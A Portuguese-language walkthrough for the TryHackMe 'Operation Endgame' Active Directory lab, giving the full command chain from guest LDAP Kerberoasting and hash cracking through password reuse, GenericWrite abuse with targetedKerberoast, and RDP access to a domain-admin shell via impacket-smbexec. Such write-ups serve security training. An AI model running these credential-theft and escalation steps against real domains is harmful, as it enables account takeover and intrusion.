# Operation Endgame - guia de resolução

Sala: [Operation Endgame](https://tryhackme.com/room/operationendgame) · Tipo: Challenge · Dificuldade: Hard

Use a Kali local conectada à VPN do TryHackMe e inicie somente a Lab Machine da sala. Os comandos abaixo devem ser dirigidos ao controlador de domínio dessa instância. Substitua `<IP>` e os campos entre `<...>` pelos valores que você obtiver.

## 1. Enumerar o domínio e obter a primeira conta

```bash
nmap -Pn -n -sC -sV -p 53,88,135,139,389,445,636,3268,3269,3389 <IP>
echo '<IP> ad.thm.local thm.local' | sudo tee -a /etc/hosts
nxc smb ad.thm.local -u guest -p '' --shares
nxc ldap ad.thm.local -u guest -p ''
```

O domínio é `thm.local` e a autenticação de convidado no LDAP permite solicitar tickets de serviço. Grave os hashes Kerberos TGS e quebre o da conta `CODY_ROY` com a wordlist da Kali:

```bash
nxc ldap ad.thm.local -u guest -p '' --kerberoasting cody_tgs.txt
john --format=krb5tgs --wordlist=/usr/share/wordlists/rockyou.txt cody_tgs.txt
john --show --format=krb5tgs cody_tgs.txt
```

Se `rockyou.txt` ainda estiver compactada, descompacte-a localmente. Confirme que a senha recuperada autentica `CODY_ROY` no SMB. Enumere os usuários pelo LDAP e teste a reutilização *dessa senha* em `ZACHARY_HUNT`:

```bash
nxc ldap ad.thm.local -u CODY_ROY -p '<SENHA_CODY>' --users
nxc smb ad.thm.local -u ZACHARY_HUNT -p '<SENHA_CODY>'
```

## 2. Explorar o relacionamento GenericWrite

Colete os relacionamentos do Active Directory com a conta obtida e examine, no BloodHound, as permissões de saída de `ZACHARY_HUNT`:

```bash
bloodhound-python -u ZACHARY_HUNT -p '<SENHA_CODY>' \
  -d thm.local -ns <IP> -c All --zip
```

O grafo mostra **GenericWrite** sobre `JERRI_LANCASTER`. Essa permissão permite adicionar temporariamente um SPN ao usuário, requisitar seu TGS e remover o SPN. Use o [targetedKerberoast](https://github.com/ShutdownRepo/targetedKerberoast) com a conta de `ZACHARY_HUNT`:

```bash
python3 targetedKerberoast.py -v -d thm.local \
  -u ZACHARY_HUNT -p '<SENHA_CODY>' \
  --dc-host ad.thm.local --request-user JERRI_LANCASTER \
  | tee jerri_tgs.txt
john --format=krb5tgs --wordlist=/usr/share/wordlists/rockyou.txt jerri_tgs.txt
john --show --format=krb5tgs jerri_tgs.txt
```

Confira na saída que o SPN foi removido. Se a ferramenta não conseguir localizar o controlador, ajuste a resolução de `ad.thm.local` no `/etc/hosts` e a hora da Kali para que Kerberos funcione.

## 3. Encontrar a credencial administrativa e a flag

`JERRI_LANCASTER` pertence ao grupo que pode acessar a máquina por RDP. Entre com a senha revelada pelo ticket e leia o script de sincronização:

```bash
xfreerdp3 /v:ad.thm.local /u:JERRI_LANCASTER \
  /p:'<SENHA_JERRI>' /dynamic-resolution /cert:ignore
```

Na sessão Windows, abra `cmd` ou PowerShell e execute:

```powershell
Get-Content C:\Scripts\syncer.ps1
```

O script contém uma credencial para `SANFORD_DAUGHERTY`. Valide-a e veja se o SMB indica acesso administrativo:

```bash
nxc smb ad.thm.local -u SANFORD_DAUGHERTY -p '<SENHA_SANFORD>'
```

Com esse acesso, use `impacket-smbexec` (em algumas instalações, `smbexec.py`) e leia o arquivo da área de trabalho do administrador:

```bash
impacket-smbexec 'THM.LOCAL/SANFORD_DAUGHERTY:<SENHA_SANFORD>@ad.thm.local'
type C:\Users\Administrator\Desktop\flag.txt.txt
```

Resposta: `THM{INF...}`

## Perguntas e respostas mascaradas

| # | Pergunta | Resposta mascarada |
| --- | --- | --- |
| 1 | What's the flag? | `THM{INF...}` |

## Arquivos auxiliares

Nenhum arquivo auxiliar fixo é necessário. Os arquivos de ticket e do BloodHound são gerados durante a análise e podem ser removidos da Kali ao terminar.
